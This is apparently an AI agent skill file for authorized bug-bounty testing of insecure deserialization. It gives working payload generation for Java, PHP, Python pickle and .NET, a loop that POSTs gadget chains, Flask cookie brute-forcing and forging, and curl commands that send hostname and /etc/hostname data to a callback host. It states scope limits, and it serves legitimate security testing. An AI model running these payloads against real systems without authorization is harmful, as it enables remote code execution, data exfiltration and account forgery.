---
name: deserialization
description: "Invoke this skill when the task is testing for insecure deserialization vulnerabilities on an authorized target: Java, PHP, Python, Ruby, and .NET deserialization sinks, magic method exploitation, gadget chain identification, and impact proof via RCE, SSRF, or sensitive file read. Bug bounty and authorized engagement use only."
---

# Insecure Deserialization

Under an **authorized** engagement, find deserialization sinks that accept attacker-controlled serialized objects and prove the impact via the minimum confirming payload. The standing finding quality gates and the adversarial gate apply throughout. Impact proof uses a DNS/HTTP callback for blind RCE confirmation — do not run OS commands that modify state, exfiltrate data, or cause service disruption.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Sending crafted serialized payloads to endpoints on the authorized target | Sending deserialization payloads to systems not in scope |
| Confirming RCE with a DNS/HTTP callback (`nslookup your-collab.oast.pro`) | Running commands that read sensitive files, modify data, or establish persistence |
| Reading one file (e.g., `/etc/hostname`) to establish file-read impact | Reading files containing real user PII, credentials, or private keys |
| Demonstrating deserialization in a lab/staging instance with a full command chain | Running interactive shells or long-running processes on production |

## Phase 1: deserialization sink discovery

Identify inputs that likely carry serialized data:

- [ ] **Java**: HTTP parameters or bodies containing `rO0AB` (base64 of `\xac\xed\x00\x05`) or raw bytes starting with `0xaced0005`. Cookie values containing these bytes. `Content-Type: application/x-java-serialized-object`.
- [ ] **PHP**: Values containing `O:` followed by a number and colon (e.g., `O:4:"User":1:{...}`). Cookies, POST parameters, `__php_incomplete_class` strings. `unserialize()` calls on user input.
- [ ] **Python (pickle)**: Base64 blobs decoded to `\x80\x04` or `\x80\x02` (pickle opcodes). Python-specific frameworks: Celery tasks, Flask session cookies (signed but not encrypted — decode with `flask-unsign`).
- [ ] **.NET**: `VIEWSTATE` parameter (base64, may be unprotected). `BinaryFormatter`, `LosFormatter`, `NetDataContractSerializer` in SOAP/WCF endpoints. `__VIEWSTATEGENERATOR` present.
- [ ] **Ruby (Marshal)**: `\x04\x08` magic bytes. Used in Rails session cookies (older versions), Sidekiq jobs.
- [ ] **Node.js**: `node-serialize`, `serialize-javascript` with `eval`.
- [ ] **Generic**: `Content-Type: application/x-msgpack`, custom binary protocols.

## Phase 2: format-specific identification and tooling

### Java deserialization

```bash
# Check for Java serialized object signature
echo -n "rO0AB..." | base64 -d | xxd | head -2
# Should show: ac ed 00 05

# Use ysoserial to generate test payloads
# Confirm gadget chains available on target by testing each with DNS callback:
java -jar ysoserial.jar CommonsCollections1 'nslookup your-id.oast.pro' | base64 -w0 > cc1_payload.b64
java -jar ysoserial.jar CommonsCollections6 'nslookup your-id.oast.pro' | base64 -w0 > cc6_payload.b64
java -jar ysoserial.jar Spring1 'nslookup your-id.oast.pro' | base64 -w0 > spring1_payload.b64

# Send each payload and check collaborator for DNS ping
curl -X POST https://target.example.com/api/endpoint \
  -H 'Content-Type: application/x-java-serialized-object' \
  --data-binary @<(base64 -d cc1_payload.b64)
```

### PHP deserialization

```bash
# If a PHP object is found in a cookie or parameter, decode and inspect the class name
# Check for __wakeup, __destruct, __toString magic methods in the app source (codeaudit)
# Generate a payload using phpggc (PHP Generic Gadget Chains)
phpggc -l                          # list available chains
phpggc Laravel/RCE1 'nslookup your-id.oast.pro' | base64
```

### Python pickle

```python
# Generate a DNS callback pickle payload
import pickle, os, base64

class PickleRCE:
    def __reduce__(self):
        return (os.system, ('nslookup your-id.oast.pro',))

payload = base64.b64encode(pickle.dumps(PickleRCE())).decode()
print(payload)
```

### .NET ViewState

```bash
# Check if ViewState MAC validation is disabled
# If __VIEWSTATEGENERATOR is absent or MAC key is weak:
# Use ysoserial.net (Windows) or the .NET payload generators:
# ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "nslookup your-id.oast.pro" -o base64
```

### Flask session cookie

```bash
# Install flask-unsign
pip install flask-unsign
# Decode (no key needed for decode)
flask-unsign --decode --cookie "eyJ1c2VyIjoiYWRtaW4ifQ..."
# If the secret key is weak, brute-force and forge:
flask-unsign --wordlist /usr/share/seclists/Passwords/xato-net-10-million-passwords-10000.txt \
  --cookie "eyJ1c2VyIjoiYWRtaW4ifQ..." --unsign
# Forge a new cookie with elevated privilege:
flask-unsign --sign --cookie "{'user': 'admin', 'role': 'admin'}" --secret 'found-secret'
```

## Phase 3: impact confirmation

**Step 1 — Blind RCE via DNS callback:**

Send the DNS-callback payload. Record the collaborator DNS ping as primary evidence. This alone confirms RCE.

**Step 2 — HTTP callback (confirms network egress, identifies server):**

```bash
# Payload: curl to collaborator with hostname
# Java: ysoserial CommonsCollections6 'curl http://your-collab.oast.pro/$(hostname)'
# Python: os.system('curl http://your-collab.oast.pro/$(hostname)')
```

**Step 3 — File read (only if program requires severity escalation beyond DNS):**

```bash
# Java: ysoserial CommonsCollections6 'curl http://your-collab.oast.pro/$(cat /etc/hostname | base64)'
# Python: os.system('curl -d @/etc/hostname http://your-collab.oast.pro/')
```

Read `/etc/hostname` only. Record the value from the collaborator. Do not read sensitive files.

**Stop after Step 1 for critical confirmation. Steps 2–3 are only for programs that require demonstrated impact beyond DNS.**

## Phase 4: gadget chain enumeration (Java)

If the first chain does not trigger, try others systematically:

```bash
CHAINS=(CommonsCollections1 CommonsCollections2 CommonsCollections3 CommonsCollections4 \
        CommonsCollections5 CommonsCollections6 CommonsCollections7 \
        Spring1 Spring2 Hibernate1 Hibernate2 \
        ROME BeanShell1 Clojure CommonsBeanutils1 Groovy1 \
        JBossInterceptors1 JavassistWeld1 JSON1 MozillaRhino1)

for chain in "${CHAINS[@]}"; do
  echo "Testing $chain..."
  java -jar ysoserial.jar "$chain" "nslookup ${chain}.your-id.oast.pro" 2>/dev/null \
    | curl -s -X POST https://target.example.com/api/endpoint \
      -H 'Content-Type: application/x-java-serialized-object' \
      --data-binary @-
  sleep 2
done
# Monitor collaborator for which chain triggers a DNS ping
```

## Tools

| Tool | Use | Notes |
|---|---|---|
| ysoserial | Java gadget chain payload generation | Requires Java; verify image availability |
| phpggc | PHP gadget chain payload generation | Verify image availability |
| flask-unsign | Flask session cookie decode/forge | `pip install flask-unsign` |
| interactsh-client | Blind RCE DNS/HTTP callback | `interactsh-client -server oast.pro` |
| python3 | Pickle payload generation | Always available |
| curl | Payload delivery | Always available |

## Completion self-check

- [ ] Every serialized data input from Phase 1 was identified and its format determined.
- [ ] DNS callback was used as the primary RCE confirmation method.
- [ ] No command beyond DNS lookup or single file read was executed on production.
- [ ] For Java, all major gadget chains were tested before concluding no chain is available.
- [ ] Flask session cookies were checked for weak secrets before proceeding to gadget chain testing.
- [ ] Evidence includes: the payload sent, the collaborator DNS/HTTP ping, and the response body (if any).
